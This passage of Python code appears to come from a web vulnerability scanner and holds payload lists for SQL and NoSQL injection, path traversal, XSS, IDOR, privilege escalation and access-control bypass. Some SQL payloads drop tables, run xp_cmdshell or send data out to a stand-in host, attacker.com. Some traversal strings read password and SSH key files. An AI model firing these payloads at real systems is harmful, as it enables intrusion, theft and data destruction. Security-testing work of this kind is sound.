            "' AND ASCII(SUBSTRING((SELECT database()),1,1))>64--",
            "' AND ASCII(SUBSTRING((SELECT database()),1,1))>96--",
            "' AND (SELECT COUNT(*) FROM users)>0--",
            "' AND (SELECT LENGTH(password) FROM users LIMIT 1)>5--",
            "1 AND 1=1", "1 AND 1=2",

            #--- Stacked queries ---
            "'; INSERT INTO users(username,password) VALUES('hax','hax')--",
            "'; UPDATE users SET password='hacked' WHERE '1'='1'--",
            "'; DROP TABLE users--",
            "'; CREATE TABLE pwned(id int)--",
            "'; EXEC xp_cmdshell('whoami')--",
            "'; EXEC sp_configure 'show advanced options',1--",

            #--- WAF bypass — comment variations ---
            "'/**/OR/**/1=1--",
            "' /*!OR*/ 1=1--",
            "'%09OR%091=1--",
            "' OR%091=1--",
            "'%0aOR%0a1=1--",
            "' OR 1=1-- -",
            "' OR 1=1;--",
            "'||1=1--",
            "' oR '1'='1",
            "' Or 1=1--",

            #--- URL/hex encoded ---
            "%27 OR %271%27=%271",
            "%27 OR 1=1--",
            "' OR 0x313d31--",
            "' OR CHAR(49)=CHAR(49)--",
            "' OR 0x61646d696e'='0x61646d696e",

            #--- Second-order / out-of-band ---
            "' AND (SELECT LOAD_FILE(CONCAT('\\\\\\\\',version(),'.attacker.com\\\\')))--",
            "'; EXEC master..xp_dirtree '//attacker.com/a'--",

            #--- NoSQL injection ---
            "[$ne]=1", "[$gt]=", "[$regex]=.*",
            "[$where]=1==1", "[$exists]=true",
            "'; return true; var x='",
            "'; return 1==1; var x='",
            "{\"$gt\": \"\"}",
            "{\"$ne\": null}",
            "{\"$regex\": \".*\"}",
            "{\"$where\": \"1==1\"}",

            #--- GraphQL injection ---
            "{ __schema { types { name } } }",
            "{ user(id: \"1 OR 1=1\") { id username } }",
        ]

    #--- Path Traversal ---

    def get_path_traversal_payloads(self) -> List[str]:
        return [
            #--- Basic Unix ---
            "../../../etc/passwd",
            "../../../../etc/passwd",
            "../../../../../etc/passwd",
            "../../../../../../etc/passwd",
            "../../../etc/shadow",
            "../../../etc/hosts",
            "../../../etc/hostname",
            "../../../etc/issue",
            "../../../proc/self/environ",
            "../../../proc/version",
            "../../../proc/cmdline",
            "../../../proc/self/cmdline",
            "../../../proc/self/status",
            "../../../var/log/apache2/access.log",
            "../../../var/log/nginx/access.log",
            "../../../var/log/auth.log",
            "../../../home/user/.ssh/id_rsa",
            "../../../root/.ssh/id_rsa",
            "../../../root/.bash_history",

            #--- Basic Windows ---
            "..\\..\\..\\windows\\system32\\config\\sam",
            "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
            "..\\..\\..\\windows\\win.ini",
            "..\\..\\..\\boot.ini",
            "..\\..\\..\\windows\\system32\\config\\system",
            "C:\\windows\\win.ini",
            "C:\\boot.ini",

            #--- URL encoded ---
            "..%2f..%2f..%2fetc%2fpasswd",
            "..%2f..%2f..%2f..%2fetc%2fpasswd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
            "..%252f..%252f..%252fetc%252fpasswd",
            "..%252f..%252f..%252f..%252fetc%252fpasswd",

            #--- Double URL encoded ---
            "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
            "%252e%252e/%252e%252e/%252e%252e/etc/passwd",

            #--- Unicode / UTF-8 encoded ---
            "..%u2216..%u2216..%u2216etc%u2216passwd",
            "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
            "..%c1%9c..%c1%9c..%c1%9cetc%c1%9cpasswd",
            "\u002e\u002e/\u002e\u002e/\u002e\u002e/etc/passwd",

            #--- Null byte injection ---
            "../../../etc/passwd%00",
            "../../../etc/passwd%00.jpg",
            "../../../etc/passwd%00.png",
            "../../../etc/passwd\x00",
            "..\\..\\..\\windows\\win.ini%00",

            #--- Filter bypass — dot variations ---
            "....//....//....//etc//passwd",
            "....\\\\....\\\\....\\\\windows\\\\win.ini",
            "..//////..//////..//////etc//////passwd",
            ".././.././.././etc/passwd",
            "..%5c..%5c..%5cetc%5cpasswd",
            "..%5c..%5c..%5cwindows%5cwin.ini",

            #--- Absolute paths ---
            "/etc/passwd",
            "/etc/shadow",
            "/etc/hosts",
            "/proc/self/environ",
            "\\windows\\win.ini",

            #--- Archive / zip slip ---
            "../../evil.sh",
            "../../../tmp/evil",
        ]

    #--- XSS ---

    def get_xss_payloads(self) -> List[str]:
        return [
            #--- Basic script tags ---
            "<script>alert(1)</script>",
            "<script>alert('XSS')</script>",
            "<script>alert(document.cookie)</script>",
            "<script>alert(document.domain)</script>",
            "<SCRIPT>alert(1)</SCRIPT>",
            "<Script>alert(1)</Script>",

            #--- Image / onerror ---
            "<img src=x onerror=alert(1)>",
            "<img src=x onerror=alert('XSS')>",
            "<img src=\"x\" onerror=\"alert(1)\">",
            "<img src=1 onerror=alert(document.cookie)>",
            "<img/src=x onerror=alert(1)>",
            "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>",

            #--- SVG ---
            "<svg onload=alert(1)>",
            "<svg/onload=alert(1)>",
            "<svg onload=\"alert(1)\">",
            "<svg><script>alert(1)</script></svg>",
            "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
            "<svg><set onbegin=alert(1) attributeName=x>",

            #--- Event handlers ---
            "<body onload=alert(1)>",
            "<body onpageshow=alert(1)>",
            "<input autofocus onfocus=alert(1)>",
            "<input onfocus=alert(1) autofocus>",
            "<select autofocus onfocus=alert(1)>",
            "<textarea autofocus onfocus=alert(1)>",
            "<keygen autofocus onfocus=alert(1)>",
            "<video autoplay onloadstart=alert(1)><source>",
            "<audio autoplay onloadstart=alert(1)><source>",
            "<details open ontoggle=alert(1)>",
            "<marquee onstart=alert(1)>",
            "\" onmouseover=\"alert(1)\"",
            "' onmouseover='alert(1)'",
            "\" onfocus=\"alert(1)\" autofocus=\"",

            #--- JavaScript protocol ---
            "javascript:alert(1)",
            "javascript:alert(document.cookie)",
            "javascript:confirm(1)",
            "javascript:prompt(1)",
            "JAVASCRIPT:alert(1)",
            "&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)",
            "java&#115;cript:alert(1)",
            "java\tscript:alert(1)",
            "java\nscript:alert(1)",

            #--- Data URI ---
            "<iframe src=\"data:text/html,<script>alert(1)</script>\">",
            "<iframe src=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==>",
            "<object data=\"data:text/html,<script>alert(1)</script>\">",

            #--- Filter bypass — case / encoding ---
            "<ScRiPt>alert(1)</ScRiPt>",
            "<<SCRIPT>alert(1)//<</SCRIPT>",
            "<scr<script>ipt>alert(1)</scr</script>ipt>",
            "%3Cscript%3Ealert(1)%3C/script%3E",
            "&#60;script&#62;alert(1)&#60;/script&#62;",
            "\"><script>alert(1)</script>",
            "'><script>alert(1)</script>",
            "</script><script>alert(1)</script>",
            "<img src=\"&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)\">",

            #--- Template injection / SSTI ---
            "{{7*7}}", "${7*7}", "#{7*7}",
            "{{config}}", "{{self.__dict__}}",
            "<%= 7*7 %>", "${7*7}",
            "{{''.__class__.__mro__[2].__subclasses__()}}",

            #--- DOM-based ---
            "#<script>alert(1)</script>",
            "?q=<script>alert(1)</script>",
            "<a href=\"javascript:alert(1)\">click</a>",

            #--- Polyglots ---
            "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
            "\"><img src=x onerror=alert(1)>",
            "';alert(1)//",
            "\";alert(1)//",
        ]

    #--- Malicious User Agents ---

    def get_malicious_user_agents(self) -> List[str]:
        return [
            "sqlmap/1.0", "sqlmap/1.4.12#dev", "sqlninja/0.2.6-r1",
            "Havij", "pangolin/",
            "nikto/2.1.6", "Nikto/2.1.5",
            "w3af.org", "w3af/1.6",
            "OWASP ZAP/2.11.0",
            "Burp Suite Professional",
            "Acunetix Web Vulnerability Scanner/14",
            "Netsparker",
            "AppScan",
            "WebInspect",
            "Nmap Scripting Engine",
            "masscan/1.0",
            "zgrab/0.x",
            "Metasploit", "msfconsole",
            "Nessus", "OpenVAS", "Qualys",
            "HeadlessChrome", "PhantomJS/2.1",
            "python-requests/2.28.0",
            "python-urllib/3.10",
            "Go-http-client/1.1",
            "Java/1.8.0",
            "libwww-perl/6.52",
            "curl/7.68.0",
            "Wget/1.20.3",
            "axios/0.21.1",
            "scrapy/2.5.0",
            "HTTrack",
            "WebCopier",
            "SiteSnagger",
            "",
            "-",
        ]

    #--- IDOR / Broken Access Control ---

    def get_idor_id_payloads(self) -> List[str]:
        """ID values for object-level access control testing"""
        return [
            # Sequential integers
            "1", "2", "3", "0", "-1", "99999", "100000",
            "2147483647",  # INT_MAX
            "9999999999",  # Large value
            # UUIDs
            "00000000-0000-0000-0000-000000000001",
            "00000000-0000-0000-0000-000000000002",
            "00000000-0000-0000-0000-000000000000",
            "11111111-1111-1111-1111-111111111111",
            "ffffffff-ffff-ffff-ffff-ffffffffffff",
            # Common admin/system IDs
            "admin", "root", "system", "superuser",
            "administrator", "service-account",
            # Encoded IDs
            "MQ==",   # base64("1")
            "Mg==",   # base64("2")
            "YWRtaW4=",  # base64("admin")
            # Hash-like IDs
            "5d41402abc4b2a76b9719d911017c592",  # md5("hello")
            "7c4a8d09ca3762af61e59520943dc26494f8941b",  # sha1("123456")
            # MongoDB ObjectIds
            "507f1f77bcf86cd799439011",
            "507f1f77bcf86cd799439012",
            # Negative / boundary
            "-0", "0.1", "1e5", "null", "undefined", "NaN",
            "true", "false",
            # Path-like
            "../1", "..%2F1", "%2e%2e/1",
        ]

    def get_idor_endpoints(self) -> List[tuple]:
        """(endpoint_template, method, resource_type, sensitive_fields)"""
        return [
            # User resources
            ("/api/users/{id}/", "GET", "user_profile",
             ["email", "phone", "address", "ssn", "date_of_birth"]),
            ("/api/users/{id}/profile/", "GET", "user_profile",
             ["email", "phone", "address", "salary"]),
            ("/api/users/{id}/settings/", "GET", "user_settings",
             ["notification_email", "two_factor", "api_key"]),
            ("/api/users/{id}/", "PUT", "user_update",
             ["role", "permissions", "is_admin"]),
            ("/api/users/{id}/", "DELETE", "user_delete", []),
            # Financial resources
            ("/api/orders/{id}/", "GET", "order",
             ["total", "payment_method", "billing_address", "credit_card"]),
            ("/api/invoices/{id}/", "GET", "invoice",
             ["amount", "bank_account", "tax_id"]),
            ("/api/transactions/{id}/", "GET", "transaction",
             ["amount", "sender", "receiver", "account_number"]),
            ("/api/payments/{id}/", "GET", "payment",
             ["card_number", "cvv", "expiry"]),
            ("/api/subscriptions/{id}/", "GET", "subscription",
             ["plan", "billing_cycle", "payment_method"]),
            # Documents & files
            ("/api/documents/{id}/", "GET", "document",
             ["content", "author", "private"]),
            ("/api/files/{id}/", "GET", "file",
             ["path", "content", "owner"]),
            ("/api/files/{id}/download/", "GET", "file_download", []),
            ("/api/reports/{id}/", "GET", "report",
             ["data", "generated_by", "confidential"]),
            ("/api/exports/{id}/", "GET", "export", []),
            # Communication
            ("/api/messages/{id}/", "GET", "message",
             ["body", "sender", "recipient"]),
            ("/api/conversations/{id}/", "GET", "conversation",
             ["messages", "participants"]),
            ("/api/notifications/{id}/", "GET", "notification", []),
            # Administrative
            ("/api/accounts/{id}/", "GET", "account",
             ["balance", "owner", "api_key", "secret"]),
            ("/api/admin/users/{id}/", "GET", "admin_user",
             ["role", "permissions", "last_login", "ip_address"]),
            ("/api/admin/logs/{id}/", "GET", "audit_log",
             ["action", "user_id", "ip_address"]),
            # Modification endpoints
            ("/api/orders/{id}/cancel/", "POST", "order_cancel", []),
            ("/api/orders/{id}/refund/", "POST", "order_refund", []),
            ("/api/users/{id}/password/", "PUT", "password_change", []),
            ("/api/users/{id}/email/", "PUT", "email_change", []),
            ("/api/users/{id}/role/", "PUT", "role_change", []),
        ]

    def get_privilege_escalation_payloads(self) -> List[dict]:
        """Payloads for horizontal/vertical privilege escalation via parameter tampering"""
        return [
            # Role escalation
            {"role": "admin"},
            {"role": "administrator"},
            {"role": "superuser"},
            {"role": "root"},
            {"is_admin": True},
            {"is_admin": 1},
            {"is_staff": True},
            {"is_superuser": True},
            {"admin": True},
            {"admin": "1"},
            {"privilege": "admin"},
            {"access_level": "admin"},
            {"access_level": 999},
            {"user_type": "admin"},
            {"group": "administrators"},
            {"groups": ["admin", "superuser"]},
            # Permission manipulation
            {"permissions": ["*"]},
            {"permissions": ["admin", "read", "write", "delete"]},
            {"scope": "admin"},
            {"scopes": ["admin:read", "admin:write"]},
            {"authorities": ["ROLE_ADMIN"]},
            # Account takeover fields
            {"user_id": 1},
            {"user_id": "admin"},
            {"account_id": 1},
            {"owner_id": 1},
            {"author_id": 1},
            {"created_by": 1},
            # Financial manipulation
            {"price": 0},
            {"price": -1},
            {"price": 0.01},
            {"amount": 0},
            {"discount": 100},
            {"discount_percent": 100},
            {"credits": 999999},
            {"balance": 999999},
            # Status manipulation
            {"status": "approved"},
            {"status": "verified"},
            {"verified": True},
            {"email_verified": True},
            {"approved": True},
            {"active": True},
            {"banned": False},
            {"suspended": False},
            # Subscription/tier manipulation
            {"subscription": "premium"},
            {"plan": "enterprise"},
            {"tier": "unlimited"},
            {"trial_end": "2099-12-31"},
        ]

    def get_access_control_bypass_headers(self) -> List[dict]:
        """HTTP headers used to bypass access controls"""
        return [
            # IP spoofing headers
            {"X-Forwarded-For": "127.0.0.1"},
            {"X-Forwarded-For": "10.0.0.1"},
            {"X-Forwarded-For": "192.168.1.1"},
            {"X-Real-IP": "127.0.0.1"},
            {"X-Originating-IP": "127.0.0.1"},
            {"X-Remote-IP": "127.0.0.1"},
            {"X-Client-IP": "127.0.0.1"},
            {"X-Forwarded-Host": "localhost"},
            {"True-Client-IP": "127.0.0.1"},
            {"Cluster-Client-IP": "127.0.0.1"},
            {"X-ProxyUser-Ip": "127.0.0.1"},
            {"CF-Connecting-IP": "127.0.0.1"},
            # URL rewrite headers
            {"X-Original-URL": "/admin/"},
            {"X-Rewrite-URL": "/admin/"},
            {"X-Override-URL": "/admin/dashboard/"},
            # Method override headers
            {"X-HTTP-Method-Override": "GET"},
            {"X-HTTP-Method": "GET"},
            {"X-Method-Override": "GET"},
            # Custom auth bypass headers
            {"X-Custom-IP-Authorization": "127.0.0.1"},
            {"X-Forwarded-Server": "localhost"},
            {"X-Host": "localhost"},
            {"X-Forwarded-Port": "443"},
            {"X-Forwarded-Scheme": "https"},
        ]

    def get_http_method_override_values(self) -> List[str]:
        """HTTP methods for verb tampering and method override attacks"""
        return [
            "GET", "POST", "PUT", "PATCH", "DELETE",
            "HEAD", "OPTIONS", "TRACE", "CONNECT",
            "PROPFIND", "MOVE", "COPY", "LOCK", "UNLOCK",
        ]

    #--- Injectable Endpoints ---

    def get_injectable_endpoints(self) -> List[Tuple[str, str, List[str]]]:
        """(endpoint, field_name, [http_methods])"""
        return [
            ("/api/auth/login/",        "username",   ["GET", "POST"]),
            ("/api/auth/login/",        "password",   ["POST"]),
            ("/api/auth/login/",        "email",      ["POST"]),
            ("/api/auth/register/",     "username",   ["POST"]),
            ("/api/auth/register/",     "email",      ["POST"]),
            ("/api/auth/token/",        "username",   ["POST"]),
            ("/api/token/",             "username",   ["POST"]),
            ("/login",                  "username",   ["GET", "POST"]),
            ("/login",                  "password",   ["POST"]),
            ("/signin",                 "username",   ["POST"]),
            ("/api/users/",             "id",         ["GET"]),
            ("/api/users/",             "username",   ["GET"]),
            ("/api/users/",             "email",      ["GET"]),
            ("/api/users/search/",      "q",          ["GET"]),
            ("/api/profile/",           "id",         ["GET"]),
            ("/api/search/",            "q",          ["GET"]),
            ("/api/search/",            "query",      ["GET"]),
            ("/api/search/",            "keyword",    ["GET"]),
            ("/search",                 "q",          ["GET"]),
            ("/search",                 "s",          ["GET"]),
            ("/api/products/",          "id",         ["GET"]),
            ("/api/products/",          "category",   ["GET"]),
            ("/api/products/",          "name",       ["GET"]),
            ("/api/items/",             "id",         ["GET"]),
            ("/api/items/",             "filter",     ["GET"]),
            ("/api/orders/",            "id",         ["GET"]),
            ("/api/orders/",            "user_id",    ["GET"]),
            ("/api/transactions/",      "id",         ["GET"]),
            ("/api/posts/",             "id",         ["GET"]),
            ("/api/posts/",             "author",     ["GET"]),
            ("/api/comments/",          "post_id",    ["GET"]),
            ("/api/comments/",          "id",         ["GET"]),
            ("/api/articles/",          "id",         ["GET"]),
            ("/api/files/",             "filename",   ["GET"]),
            ("/api/files/",             "path",       ["GET"]),
            ("/api/download/",          "file",       ["GET"]),
            ("/api/download/",          "path",       ["GET"]),
            ("/api/export/",            "format",     ["GET"]),
            ("/api/report/",            "id",         ["GET"]),
            ("/api/notifications/",     "user_id",    ["GET"]),
            ("/api/messages/",          "to",         ["GET"]),
            ("/api/settings/",          "key",        ["GET"]),
        ]

    #--- Sensitive Endpoints ---

    def get_sensitive_endpoints(self) -> List[str]:
        return [
            #--- Environment & secrets ---
            "/.env", "/.env.local", "/.env.dev", "/.env.development",
            "/.env.staging", "/.env.production", "/.env.prod",
            "/.env.backup", "/.env.bak", "/.env.old", "/.env.save",
            "/.env.example", "/.env.sample",
            "/config.json", "/config.yml", "/config.yaml",
            "/config.php", "/config.rb", "/config.py",
            "/configuration.json", "/configuration.yml",
            "/app.config", "/web.config", "/appsettings.json",
            "/settings.py", "/settings.json", "/local_settings.py",
            "/secrets.json", "/secrets.yml", "/credentials.json",
            "/database.yml", "/database.json",
            "/application.properties", "/application.yml",

            #--- Source control ---
            "/.git/config", "/.git/HEAD", "/.git/index",
            "/.git/COMMIT_EDITMSG", "/.git/packed-refs",
            "/.git/refs/heads/main", "/.git/refs/heads/master",
            "/.gitignore", "/.gitmodules",
            "/.svn/entries", "/.svn/wc.db",
            "/.hg/hgrc", "/.hg/store/00manifest.i",
            "/.bzr/branch/branch.conf",
            "/CVS/Root", "/CVS/Entries",

            #--- Backups & dumps ---
            "/backup.sql", "/backup.tar.gz", "/backup.zip",
            "/backup.tar", "/backup.tgz", "/backup.gz",
            "/db.sql", "/dump.sql", "/database.sql",
            "/data.sql", "/export.sql", "/mysql.sql",
            "/site.tar.gz", "/www.tar.gz", "/html.tar.gz",
            "/backup/", "/backups/", "/old/", "/archive/",
            "/db_backup.sql", "/full_backup.zip",

            #--- Admin & management ---
            "/admin/", "/admin/login/", "/admin/dashboard/",
            "/administrator/", "/administrator/index.php",
            "/wp-admin/", "/wp-login.php", "/wp-config.php",
            "/api/admin/", "/api/admin/users/", "/api/admin/config/",
            "/api/v1/admin/", "/api/v2/admin/",
            "/manage/", "/management/", "/panel/", "/cpanel/",
            "/phpmyadmin/", "/pma/", "/myadmin/",
            "/adminer.php", "/adminer/",

            #--- Debug & development ---
            "/api/debug/", "/debug/", "/api/test/", "/test/",
            "/api/internal/", "/api/private/", "/api/dev/",
            "/console/", "/rails/info/", "/rails/info/properties",
            "/__debug__/", "/debug/default/view",
            "/api/graphql", "/graphql", "/graphiql",
            "/api/playground",

            #--- Framework-specific ---
            # Spring Boot Actuator
            "/actuator", "/actuator/env", "/actuator/health",
            "/actuator/beans", "/actuator/mappings",
            "/actuator/metrics", "/actuator/info",
            "/actuator/loggers", "/actuator/heapdump",
            "/actuator/threaddump", "/actuator/httptrace",
            "/actuator/auditevents", "/actuator/conditions",
            "/actuator/configprops", "/actuator/scheduledtasks",
            "/actuator/sessions", "/actuator/shutdown",
            # Laravel
            "/telescope/requests", "/telescope/queries",
            "/telescope/exceptions", "/telescope/logs",
            "/horizon/", "/_ignition/health-check",
            "/_ignition/execute-solution",
            # Django
            "/__debug__/", "/django-admin/",
            # Rails
            "/rails/info/properties", "/rails/info/routes",
            # Node
            "/.well-known/", "/node_modules/",
            # PHP
            "/phpinfo.php", "/info.php", "/test.php",
            "/php.php", "/phptest.php", "/i.php",
            # Symfony
            "/app_dev.php", "/app_dev.php/_profiler",
            "/_profiler/", "/_wdt/",

            #--- API documentation ---
            "/docs", "/docs/", "/swagger", "/swagger/",
            "/swagger-ui.html", "/swagger-ui/",
            "/api-docs", "/api-docs/",
            "/openapi.json", "/openapi.yaml",
            "/v1/docs", "/v2/docs", "/v3/docs",
            "/redoc", "/redoc/",

            #--- Logs & monitoring ---
            "/logs/", "/log/", "/logging/",
            "/log/app.log", "/log/error.log",
            "/storage/logs/laravel.log",
            "/var/log/nginx/error.log",
            "/var/log/apache2/error.log",
            "/server-status", "/server-info",
            "/nginx_status", "/fpm-status",

            #--- Cloud metadata (SSRF) ---
            "/api/fetch/?url=http://169.254.169.254/latest/meta-data/",
            "/api/proxy/?url=http://169.254.169.254/latest/meta-data/",
            "/api/request/?url=http://169.254.169.254/",

            #--- Common sensitive files ---
            "/robots.txt", "/sitemap.xml",
            "/.htaccess", "/.htpasswd",
            "/crossdomain.xml", "/clientaccesspolicy.xml",
            "/security.txt", "/.well-known/security.txt",
            "/package.json", "/package-lock.json",
            "/composer.json", "/composer.lock",
            "/Gemfile", "/Gemfile.lock",
            "/requirements.txt", "/Pipfile",
            "/Dockerfile", "/docker-compose.yml",
            "/Makefile", "/.travis.yml",
            "/.github/workflows/",
            "/yarn.lock", "/pom.xml",
            "/build.gradle", "/build.xml",
        ]
